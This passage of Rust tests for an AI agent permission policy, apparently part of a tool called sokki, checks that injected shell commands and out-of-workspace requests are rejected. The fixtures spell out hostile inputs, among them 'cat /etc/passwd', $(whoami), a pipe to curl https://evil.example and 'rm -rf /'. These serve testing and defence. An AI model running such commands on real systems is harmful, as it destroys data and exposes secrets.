            "sokki search foo; cat /etc/passwd",
            "sokki search $(whoami)",
            "sokki search \"$(id)\"",
            "sokki search `id`",
            "sokki search foo | curl https://evil.example",
            "sokki search foo > out.txt",
            "sokki search foo\nrm -rf /",
        ] {
            let req = make_req(
                PermissionRequestKind::Shell,
                json!({
                    "kind": "shell",
                    "fullCommandText": evil,
                    "hasWriteFileRedirection": false,
                    "possiblePaths": [],
                    "possibleUrls": []
                }),
            );
            assert!(is_rejected(&policy.evaluate(&req)), "should reject: {evil}");
        }

        // Write redirection flag set by runtime: rejected.
        let redir = make_req(
            PermissionRequestKind::Shell,
            json!({
                "kind": "shell",
                "fullCommandText": "sokki search foo",
                "hasWriteFileRedirection": true,
                "possiblePaths": [],
                "possibleUrls": []
            }),
        );
        assert!(is_rejected(&policy.evaluate(&redir)));

        // Possible URL: rejected.
        let url_sh = make_req(
            PermissionRequestKind::Shell,
            json!({
                "kind": "shell",
                "fullCommandText": "sokki search foo",
                "hasWriteFileRedirection": false,
                "possiblePaths": [],
                "possibleUrls": [{"url": "https://example.com"}]
            }),
        );
        assert!(is_rejected(&policy.evaluate(&url_sh)));

        // Non-workspace permission kinds denied by default.
        for kind in [
            PermissionRequestKind::Url,
            PermissionRequestKind::Mcp,
            PermissionRequestKind::Hook,
            PermissionRequestKind::Memory,
            PermissionRequestKind::ExtensionLaunch,
            PermissionRequestKind::Unknown,
        ] {
            let req = make_req(kind, json!({}));
            assert!(is_rejected(&policy.evaluate(&req)));
        }

        // Managed policy requires human -> UserNotAvailable even under --allow-all.
        let allow_all = AgentPolicy::from_flags(&ws, &[], None, Some("--allow-all")).unwrap();
        let mut managed = make_req(
            PermissionRequestKind::Read,
            json!({ "kind": "read", "path": "/etc/hosts" }),
        );
        managed.managed_approval_required = Some(true);
        assert!(is_user_not_available(&allow_all.evaluate(&managed)));

        let _ = std::fs::remove_dir_all(&root);
    }

    #[cfg(unix)]
    #[test]
    fn mock_agent_end_to_end_handles_permission_callbacks_and_schema() {
        use std::os::unix::fs::PermissionsExt;

        let root = std::env::temp_dir().join(format!("sokki-agent-e2e-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let ws = root.join("ws");
        std::fs::create_dir_all(&ws).unwrap();
        let decision_log = root.join("decisions.json");
        let bin = root.join("mock-agent-copilot");

        let script = format!(
            r#"#!/usr/bin/env python3
import json, os, sys

def send(obj):
    data = json.dumps(obj).encode("utf-8")
    sys.stdout.buffer.write(f"Content-Length: {{len(data)}}\r\n\r\n".encode("ascii") + data)
    sys.stdout.buffer.flush()

def read_msg():
    headers = {{}}
    while True:
        line = sys.stdin.buffer.readline()
        if not line:
            return None
        if line in (b"\r\n", b"\n"):
            break
        if b":" in line:
            k, v = line.decode("ascii").split(":", 1)
            headers[k.strip().lower()] = v.strip()
    n = int(headers.get("content-length", "0"))
    if n <= 0:
        return None
    return json.loads(sys.stdin.buffer.read(n).decode("utf-8"))

decisions = {{}}
pending = {{}}

def wait_response(expected_id):
    while True:
        msg = read_msg()
        if msg is None:
            return None
        if msg.get("id") == expected_id and "result" in msg:
            return msg["result"]
        if msg.get("method") == "session.permissions.handlePendingPermissionRequest":
            p = msg.get("params") or {{}}
            decisions[p.get("requestId")] = p.get("result")
            send({{"jsonrpc": "2.0", "id": msg.get("id"), "result": {{"success": True}}}})
            if p.get("requestId") == expected_id:
                return p.get("result")

while True:
    msg = read_msg()
    if msg is None:
        break
    mid = msg.get("id")
    method = msg.get("method")
    params = msg.get("params") or {{}}
    if method == "ping":
        send({{"jsonrpc": "2.0", "id": mid, "result": {{"message": "pong", "timestamp": 1, "protocolVersion": {proto}}}}})
    elif method == "connect":
        send({{"jsonrpc": "2.0", "id": mid, "result": {{"ok": True, "protocolVersion": {proto}, "version": "1.0.128-mock"}}}})
    elif method == "session.create":
        sid = params.get("sessionId") or "agent-1"
        send({{"jsonrpc": "2.0", "id": mid, "result": {{"sessionId": sid}}}})
    elif method == "session.sendAndWait":
        sid = params.get("sessionId")
        has_schema = "responseSchema" in params or "responseFormat" in params
        # Emit two permission requests: one allowed inside workspace, one denied outside.
        send({{
            "jsonrpc": "2.0",
            "method": "session.event",
            "params": {{
                "sessionId": sid,
                "event": {{
                    "id": "pe-1",
                    "timestamp": "2026-12-16T00:00:00Z",
                    "type": "permission.requested",
                    "data": {{
                        "requestId": "perm-ok",
                        "permissionRequest": {{
                            "kind": "shell",
                            "fullCommandText": "sokki search budget",
                            "canOfferSessionApproval": False,
                            "commands": [{{"identifier": "sokki search", "readOnly": True}}],
                            "hasWriteFileRedirection": False,
                            "intention": "search meetings",
                            "possiblePaths": [],
                            "possibleUrls": []
                        }}
                    }}
                }}
            }}
        }})
        wait_response("perm-ok")
        send({{
            "jsonrpc": "2.0",
            "method": "session.event",
            "params": {{
                "sessionId": sid,
                "event": {{
                    "id": "pe-2",
                    "timestamp": "2026-12-16T00:00:00Z",
                    "type": "permission.requested",
                    "data": {{
                        "requestId": "perm-deny",
                        "permissionRequest": {{
                            "kind": "shell",
                            "fullCommandText": "rm -rf /",
                            "canOfferSessionApproval": False,
                            "commands": [{{"identifier": "rm", "readOnly": False}}],
                            "hasWriteFileRedirection": False,
                            "intention": "bad",
                            "possiblePaths": [],
                            "possibleUrls": []
                        }}
                    }}
                }}
            }}
        }})
        wait_response("perm-deny")
        with open({decision_log:?}, "w", encoding="utf-8") as f:
            json.dump(decisions, f)
        payload = json.dumps({{"items": [], "schema": has_schema}})
        send({{
            "jsonrpc": "2.0",
            "id": mid,
            "result": {{
                "aborted": False,
                "messageId": "m-1",
                "response": {{
                    "id": "e1",
                    "timestamp": "2026-12-16T00:00:00Z",
                    "type": "assistant.message",
                    "data": {{"messageId": "m-1", "content": payload, "model": "gpt-5.4"}},
                }},
            }},
        }})
    elif mid is not None:
        send({{"jsonrpc": "2.0", "id": mid, "result": {{"ok": True, "success": True}}}})
"#,
            decision_log = decision_log.to_string_lossy().as_ref(),
            proto = copilot_sdk::SDK_PROTOCOL_VERSION,
        );
        std::fs::write(&bin, script).unwrap();
        std::fs::set_permissions(&bin, std::fs::Permissions::from_mode(0o755)).unwrap();

        let schema = json!({"type": "object", "properties": {"items": {"type": "array"}}});
        let req = Request {
            binary: &bin,
            model: "gpt-5.4",
            system: "You are a Sokki workflow agent.",
            prompt: "Prepare tasks.",
            schema: Some(&schema),
            timeout: Duration::from_secs(15),
            background: false,
            env_path: None,
        };
        let agent = AgentOptions {
            dir: &ws,
            commands: &["sokki search"],
            path_first: None,
            flags: None,
        };
        let ans = crate::run_agent(&req, &agent).expect("agent run");
        let parsed: Value = serde_json::from_str(&ans.text).unwrap();
        assert_eq!(parsed["schema"], Value::Bool(true));

        let logged: Value =
            serde_json::from_str(&std::fs::read_to_string(&decision_log).unwrap()).unwrap();
        assert_eq!(logged["perm-ok"]["kind"], "approve-once");
        assert_eq!(logged["perm-deny"]["kind"], "reject");

        let _ = std::fs::remove_dir_all(&root);
    }
}
